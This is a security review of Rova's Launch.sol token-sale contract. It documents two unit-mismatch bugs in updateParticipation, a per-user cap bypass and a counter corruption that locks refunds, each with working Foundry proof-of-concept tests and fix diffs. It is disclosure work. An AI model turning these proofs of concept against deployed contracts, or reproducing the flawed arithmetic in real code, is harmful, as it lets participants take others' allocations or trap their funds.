# Rova — Security Review

| | |
|---|---|
| **Target** | `src/Launch.sol` (876 LOC), `src/Types.sol` (134 LOC) |
| **Commit** | [`b6e0f72`](https://github.com/dpm-labs/rova-contracts/tree/b6e0f7228a068dbdfceeca0fb4b8839e3566abb5) |
| **Solc** | 0.8.22 (`via_ir`, optimizer on) |

Rova is a token-launch platform. Each `Launch` deployment runs one sale, split into **launch groups** — FCFS sales or raffles — with their own schedule, per-user min/max allocation, group-wide cap, and a whitelist of payment currencies priced in basis points. The contract custodies user payments, tracks per-user allocations in `_userTokensByLaunchGroup`, and lets operators finalize winners, refund, and withdraw.

The review covered the two Solidity files above at the commit shown. Both findings come from the same mistake in `updateParticipation`: a **currency-denominated** amount is added to or subtracted from a **token-denominated** counter. Both were submitted to the Sherlock contest and were **not included in the final judging report** (invalid under contest rules); the severities are my own assessment.

## Findings

| ID | Severity | Title | Location | Status |
|----|----------|-------|----------|--------|
| M-1 | Medium | `maxTokenAmountPerUser` bypassed when the payment currency has fewer decimals than the launch token | `src/Launch.sol#L364-L377` | Invalid under contest rules |
| M-2 | Medium | `userTokens` decremented by a currency amount, locking user funds | `src/Launch.sol#L350-L363` | Invalid under contest rules |

---

### [M-1] `maxTokenAmountPerUser` bypassed when the payment currency has fewer decimals than the launch token

**Description**

The increase branch of `updateParticipation` adds a currency delta to a token counter before comparing it to a token-denominated cap:

```solidity
// Launch.sol:364-374
} else if (newCurrencyAmount > prevInfo.currencyAmount) {
    uint256 additionalCurrencyAmount = newCurrencyAmount - prevInfo.currencyAmount;
    // Validate user new requested token amount is within launch group user allocation limits
    if (userTokenAmount + additionalCurrencyAmount > settings.maxTokenAmountPerUser) {
        revert MaxUserTokenAllocationReached(...);
    }
    // Update total tokens requested for user for launch group
    userTokens.set(request.userId, userTokenAmount + additionalCurrencyAmount);
    IERC20(request.currency).safeTransferFrom(msg.sender, address(this), additionalCurrencyAmount);
}
```

`userTokenAmount` and `maxTokenAmountPerUser` are in launch-token units (18 decimals). `additionalCurrencyAmount` is in payment-currency units (6 decimals for USDC). With fewer currency decimals the delta is negligible next to the token amount, so the cap is never reached.

**Impact**

A user can exceed `maxTokenAmountPerUser` by updating their commitment upward, taking allocation that should go to other participants. The counter is also incremented by a currency amount, corrupting `_userTokensByLaunchGroup` — the same defect class as M-2.

**Proof of concept**

`test/Launch.PoC_M1_MaxTokenBypass.t.sol`

```solidity
// SPDX-License-Identifier: GPL-3.0-only
pragma solidity ^0.8.22;

import {Test} from "forge-std/Test.sol";
import {LaunchTestBase} from "./LaunchTestBase.t.sol";
import {MockUSDC} from "./mocks/MockUSDC.sol";
import {
    LaunchGroupSettings,
    LaunchGroupStatus,
    ParticipationRequest,
    UpdateParticipationRequest,
    CurrencyConfig
} from "../src/Types.sol";

/**
 * @title PoC for M-1: maxTokenAmountPerUser bypass when currency decimals < token decimals
 *
 * Root cause: In updateParticipation(), `additionalCurrencyAmount` (currency units) is added
 * to `userTokenAmount` (token units) and compared against `maxTokenAmountPerUser` (token units).
 * When the payment currency has fewer decimals than the launch token, the currency amount is
 * numerically tiny compared to token amounts, so the max check passes even when the user
 * exceeds maxTokenAmountPerUser.
 *
 * Scenario:
 *   - Launch token: 18 decimals
 *   - Currency (USDC-like): 6 decimals
 *   - maxTokenAmountPerUser: 3000 tokens (3000 * 10^18)
 *   - User starts with 1000 tokens (1000 * 10^18), costs 1000 USDC (1000 * 10^6)
 *   - User updates to 4000 tokens (exceeds max of 3000), additional cost = 3000 USDC (3000 * 10^6)
 *   - Check: userTokenAmount(1000*10^18) + additionalCurrencyAmount(3000*10^6) > maxTokenAmountPerUser(3000*10^18)
 *   - 1000*10^18 + 3,000,000 > 3000*10^18  → FALSE (passes, bug!)
 *   - User ends up with 4000 tokens > 3000 max
 */
contract LaunchPoC_M1_MaxTokenBypass is Test, LaunchTestBase {
    MockUSDC public usdc;
    bytes32 public usdcLaunchGroupId = bytes32(uint256(2));

    function setUp() public {
        _setUpLaunch();
        vm.startPrank(admin.addr);
        usdc = new MockUSDC();

        // Setup launch group with USDC (6 decimals) as currency, launch token has 18 decimals
        // tokenPriceBps = 1 * 10^6 means 1 token = 1 USDC numerically
        CurrencyConfig memory usdcConfig =
            CurrencyConfig({tokenPriceBps: 1 * 10 ** usdc.decimals(), isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            minTokenAmountPerUser: 500 * 10 ** launch.tokenDecimals(),
            maxTokenAmountPerUser: 3000 * 10 ** launch.tokenDecimals(), // 3000 tokens max per user
            status: LaunchGroupStatus.ACTIVE
        });
        launch.createLaunchGroup(usdcLaunchGroupId, address(usdc), usdcConfig, settings);

        // Fund user1 with USDC (admin owns the freshly minted USDC)
        usdc.transfer(user1, 10_000 * 10 ** 6);
        vm.stopPrank();
    }

    function test_M1_MaxTokenAmountPerUserBypass() public {
        // User1 participates with 1000 tokens (costs 1000 USDC)
        uint256 initialTokenAmount = 1000 * 10 ** launch.tokenDecimals();
        bytes32 participationId = bytes32(uint256(100));

        ParticipationRequest memory request = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: usdcLaunchGroupId,
            launchParticipationId: participationId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: initialTokenAmount,
            currency: address(usdc),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory signature = _signRequest(abi.encode(request));

        vm.startPrank(user1);
        usdc.approve(
            address(launch),
            _getCurrencyAmount(usdcLaunchGroupId, address(usdc), initialTokenAmount)
        );
        launch.participate(request, signature);
        vm.stopPrank();

        // Verify user1 has 1000 tokens recorded
        uint256 userTokens = launch.getUserTokensByLaunchGroup(usdcLaunchGroupId, testUserId);
        assertEq(userTokens, initialTokenAmount, "User should have 1000 tokens after initial participation");

        // Now user1 tries to update to 4000 tokens — exceeds maxTokenAmountPerUser of 3000
        uint256 newTokenAmount = 4000 * 10 ** launch.tokenDecimals();
        bytes32 newParticipationId = bytes32(uint256(101));

        UpdateParticipationRequest memory updateRequest = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: usdcLaunchGroupId,
            prevLaunchParticipationId: participationId,
            newLaunchParticipationId: newParticipationId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: newTokenAmount,
            currency: address(usdc),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory updateSignature = _signRequest(abi.encode(updateRequest));

        uint256 additionalCurrencyAmount =
            _getCurrencyAmount(usdcLaunchGroupId, address(usdc), newTokenAmount - initialTokenAmount);

        vm.startPrank(user1);
        usdc.approve(address(launch), additionalCurrencyAmount);

        // This SHOULD revert with MaxUserTokenAllocationReached but does NOT due to the bug
        launch.updateParticipation(updateRequest, updateSignature);
        vm.stopPrank();

        // Verify the bug: user now has 4000 tokens despite maxTokenAmountPerUser being 3000
        uint256 updatedUserTokens = launch.getUserTokensByLaunchGroup(usdcLaunchGroupId, testUserId);
        assertEq(updatedUserTokens, newTokenAmount, "BUG: user exceeded maxTokenAmountPerUser (3000) and got 4000 tokens");
    }
}
```

`test/mocks/MockUSDC.sol`

```solidity
// SPDX-License-Identifier: GPL-3.0-only
pragma solidity ^0.8.22;

import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";

/// @notice USDC-like ERC20 with 6 decimals for M-1 PoC
contract MockUSDC is ERC20 {
    constructor() ERC20("USDC", "USDC") {
        _mint(msg.sender, 1_000_000 * 10 ** 6);
    }

    function decimals() public pure virtual override returns (uint8) {
        return 6;
    }
}
```

**Run**

```bash
cd codebases/rova
forge install foundry-rs/forge-std@3b20d60d14b343ee4f908cb8079495c07f5e8981
forge install OpenZeppelin/openzeppelin-contracts-upgradeable@3d5fa5c24c411112bab47bec25cfa9ad0af0e6e8
forge install OpenZeppelin/openzeppelin-foundry-upgrades@cbce1e00305e943aa1661d43f41e5ac72c662b07
forge test --match-path test/Launch.PoC_M1_MaxTokenBypass.t.sol -vv
```

Expected: `test_M1_MaxTokenAmountPerUserBypass` fails on the last assertion — the user holds `4000e18` against a `3000e18` cap:

```
[FAIL: BUG: user exceeded maxTokenAmountPerUser (3000) and got 4000 tokens:
  1000000000003000000000 != 4000000000000000000000]
```

**Recommendation**

Compare and store token units only:

```diff
- if (userTokenAmount + additionalCurrencyAmount > settings.maxTokenAmountPerUser) {
+ if (userTokenAmount + (request.tokenAmount - prevInfo.tokenAmount) > settings.maxTokenAmountPerUser) {
      revert MaxUserTokenAllocationReached(...);
  }
- userTokens.set(request.userId, userTokenAmount + additionalCurrencyAmount);
+ userTokens.set(request.userId, userTokenAmount + (request.tokenAmount - prevInfo.tokenAmount));
```

---

### [M-2] `userTokens` decremented by a currency amount, locking user funds

**Description**

The decrease branch subtracts `refundCurrencyAmount` — a currency amount — from the token counter:

```solidity
// Launch.sol:351-363
if (prevInfo.currencyAmount > newCurrencyAmount) {
    uint256 refundCurrencyAmount = prevInfo.currencyAmount - newCurrencyAmount;
    if (userTokenAmount - refundCurrencyAmount < settings.minTokenAmountPerUser) { ... }
    // Update total tokens requested for user for launch group
    userTokens.set(request.userId, userTokenAmount - refundCurrencyAmount);
    IERC20(request.currency).safeTransfer(msg.sender, refundCurrencyAmount);
}
```

The correct delta is `prevInfo.tokenAmount - request.tokenAmount`. Because the refund is price × amount, it is larger than the token delta, so the counter is pushed below the user's real allocation — and can underflow in the `minTokenAmountPerUser` check at L355.

Every later path that subtracts a participation's token amount then underflows:

- `cancelParticipation` → `userTokenAmount - info.tokenAmount` at **L437**
- `_processRefund` → `userTokens.set(info.userId, userTokenAmount - info.tokenAmount)` at **L620**

**Impact**

After reducing a commitment, the user can no longer cancel or claim a refund — the call reverts with a Solidity 0.8 arithmetic panic, and their payment tokens stay locked until an operator intervenes. The per-user counter no longer equals the sum of the user's participation amounts, so the min-allocation check also reads corrupted state.

**Proof of concept**

`test/Launch.PoC_M2_UserTokensAccounting.t.sol`

```solidity
// SPDX-License-Identifier: GPL-3.0-only
pragma solidity ^0.8.22;

import {Test} from "forge-std/Test.sol";
import {LaunchTestBase} from "./LaunchTestBase.t.sol";
import {
    LaunchGroupSettings,
    LaunchGroupStatus,
    ParticipationRequest,
    UpdateParticipationRequest,
    CancelParticipationRequest,
    CurrencyConfig,
    ParticipationInfo
} from "../src/Types.sol";

/**
 * @title PoC for M-2: userTokens accounting incorrect in updateParticipation
 *
 * Root cause: When a user reduces their participation token amount via updateParticipation(),
 * `_userTokensByLaunchGroup` is updated by subtracting `refundCurrencyAmount` (currency units)
 * from `userTokenAmount` (token units). It should subtract the token delta
 * (`prevInfo.tokenAmount - request.tokenAmount`).
 *
 * This causes userTokens to undercount. Later cancelParticipation() then computes
 * `userTokenAmount - info.tokenAmount` where userTokens < info.tokenAmount → underflow → revert.
 *
 * Scenario (same decimals, price = 1.5 currency units per token):
 *   - maxTokenAmountPerUser: 10000 tokens
 *   - User participates with 10000 tokens, costs 15000 currency → userTokens = 10000
 *   - User reduces to 5000 tokens, refund = 7500 currency
 *   - BUG: userTokens = 10000 - 7500 = 2500 (should be 10000 - (10000-5000) = 5000)
 *   - newInfo.tokenAmount = 5000 (correct), but userTokens = 2500 (undercounted)
 *   - User cancels: userTokenAmount(2500) - info.tokenAmount(5000) → UNDERFLOW → revert
 *   - User's funds are locked
 */
contract LaunchPoC_M2_UserTokensAccounting is Test, LaunchTestBase {
    bytes32 public m2LaunchGroupId = bytes32(uint256(3));

    function setUp() public {
        _setUpLaunch();

        // Fund user1 with enough currency for 10000-token participation at 1.5 price
        vm.startPrank(admin.addr);
        currency.transfer(user1, 30000 * 10 ** launch.tokenDecimals());
        vm.stopPrank();

        // Setup launch group, finalizesAtParticipation = false (update/cancel allowed)
        // Price: 1.5 currency units per token (tokenPriceBps = 1.5 * 10^18)
        CurrencyConfig memory currencyConfig =
            CurrencyConfig({tokenPriceBps: 15 * 10 ** 17, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            minTokenAmountPerUser: 500 * 10 ** launch.tokenDecimals(),
            maxTokenAmountPerUser: 10000 * 10 ** launch.tokenDecimals(), // 10000 tokens max per user
            status: LaunchGroupStatus.ACTIVE
        });
        vm.startPrank(manager);
        launch.createLaunchGroup(m2LaunchGroupId, address(currency), currencyConfig, settings);
        vm.stopPrank();
    }

    function test_M2_UserTokensUndercountAfterReduction() public {
        // User1 participates with 10000 tokens (at maxTokenAmountPerUser)
        uint256 initialTokenAmount = 10000 * 10 ** launch.tokenDecimals();
        bytes32 participationId = bytes32(uint256(200));

        ParticipationRequest memory request = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: m2LaunchGroupId,
            launchParticipationId: participationId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: initialTokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory signature = _signRequest(abi.encode(request));

        vm.startPrank(user1);
        currency.approve(
            address(launch),
            _getCurrencyAmount(m2LaunchGroupId, address(currency), initialTokenAmount)
        );
        launch.participate(request, signature);
        vm.stopPrank();

        // Verify userTokens = 10000 tokens
        uint256 userTokensBefore = launch.getUserTokensByLaunchGroup(m2LaunchGroupId, testUserId);
        assertEq(userTokensBefore, initialTokenAmount, "userTokens should be 10000 after participation");

        // User reduces participation to 5000 tokens (refund = 7500 currency units at 1.5 price)
        uint256 newTokenAmount = 5000 * 10 ** launch.tokenDecimals();
        bytes32 newParticipationId = bytes32(uint256(201));

        UpdateParticipationRequest memory updateRequest = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: m2LaunchGroupId,
            prevLaunchParticipationId: participationId,
            newLaunchParticipationId: newParticipationId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: newTokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory updateSignature = _signRequest(abi.encode(updateRequest));
        uint256 refundCurrencyAmount =
            _getCurrencyAmount(m2LaunchGroupId, address(currency), initialTokenAmount - newTokenAmount);

        vm.startPrank(user1);
        launch.updateParticipation(updateRequest, updateSignature);
        vm.stopPrank();

        // BUG: userTokens should be 5000 (token delta), but contract sets it to 2500 (10000 - 7500)
        uint256 userTokensAfter = launch.getUserTokensByLaunchGroup(m2LaunchGroupId, testUserId);
        // With price 1.5: 10000 tokens cost 15000 currency, reduce to 5000 tokens, refund 7500 currency
        // BUG: userTokens = 10000 - 7500 = 2500 (currency units subtracted from token units)
        // CORRECT: userTokens = 10000 - (10000 - 5000) = 5000 (token delta)
        uint256 expectedBuggy = 2500 * 10 ** launch.tokenDecimals();

        assertEq(
            userTokensAfter,
            expectedBuggy,
            "BUG: userTokens updated with currency amount instead of token delta"
        );

        // Verify newInfo has correct tokenAmount (5000)
        ParticipationInfo memory newInfo = launch.getParticipationInfo(newParticipationId);
        assertEq(newInfo.tokenAmount, newTokenAmount, "newInfo.tokenAmount should be 5000");
    }

    function test_M2_CancelUnderflowsAfterReduction() public {
        // Setup: participate with 10000, reduce to 5000 (triggers the undercount bug)
        uint256 initialTokenAmount = 10000 * 10 ** launch.tokenDecimals();
        bytes32 participationId = bytes32(uint256(300));

        ParticipationRequest memory request = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: m2LaunchGroupId,
            launchParticipationId: participationId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: initialTokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory signature = _signRequest(abi.encode(request));

        vm.startPrank(user1);
        currency.approve(
            address(launch),
            _getCurrencyAmount(m2LaunchGroupId, address(currency), initialTokenAmount)
        );
        launch.participate(request, signature);
        vm.stopPrank();

        // Reduce to 5000 tokens
        uint256 newTokenAmount = 5000 * 10 ** launch.tokenDecimals();
        bytes32 newParticipationId = bytes32(uint256(301));

        UpdateParticipationRequest memory updateRequest = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: m2LaunchGroupId,
            prevLaunchParticipationId: participationId,
            newLaunchParticipationId: newParticipationId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: newTokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory updateSignature = _signRequest(abi.encode(updateRequest));

        vm.startPrank(user1);
        launch.updateParticipation(updateRequest, updateSignature);
        vm.stopPrank();

        // Now userTokens = 2500 (buggy), but info.tokenAmount for the NEW participation = 5000
        // When cancelling: userTokenAmount(2500) - info.tokenAmount(5000) → UNDERFLOW

        bytes32 cancelId = newParticipationId;

        CancelParticipationRequest memory cancelRequest = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: m2LaunchGroupId,
            launchParticipationId: cancelId,
            userId: testUserId,
            userAddress: user1,
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory cancelSignature = _signRequest(abi.encode(cancelRequest));

        vm.startPrank(user1);
        launch.cancelParticipation(cancelRequest, cancelSignature);
        vm.stopPrank();
    }
}
```

**Run**

```bash
cd codebases/rova
forge install foundry-rs/forge-std@3b20d60d14b343ee4f908cb8079495c07f5e8981
forge install OpenZeppelin/openzeppelin-contracts-upgradeable@3d5fa5c24c411112bab47bec25cfa9ad0af0e6e8
forge install OpenZeppelin/openzeppelin-foundry-upgrades@cbce1e00305e943aa1661d43f41e5ac72c662b07
forge test --match-path test/Launch.PoC_M2_UserTokensAccounting.t.sol -vv
```

Expected:

```
[PASS] test_M2_UserTokensUndercountAfterReduction()
[FAIL: panic: arithmetic underflow or overflow (0x11)] test_M2_CancelUnderflowsAfterReduction()
```

The passing test asserts the buggy `2500e18` counter; the failing one proves cancellation reverts after a reduction.

**Recommendation**

Track the token delta:

```diff
- uint256 refundCurrencyAmount = prevInfo.currencyAmount - newCurrencyAmount;
- if (userTokenAmount - refundCurrencyAmount < settings.minTokenAmountPerUser) { ... }
- userTokens.set(request.userId, userTokenAmount - refundCurrencyAmount);
+ uint256 tokenDelta = prevInfo.tokenAmount - request.tokenAmount;
+ if (userTokenAmount - tokenDelta < settings.minTokenAmountPerUser) { ... }
+ userTokens.set(request.userId, userTokenAmount - tokenDelta);
```

---

Judging issues: [#231](https://github.com/sherlock-audit/2025-02-rova-judging/issues/231), [#312](https://github.com/sherlock-audit/2025-02-rova-judging/issues/312). Source snapshot: [`codebases/rova`](../../codebases/rova).
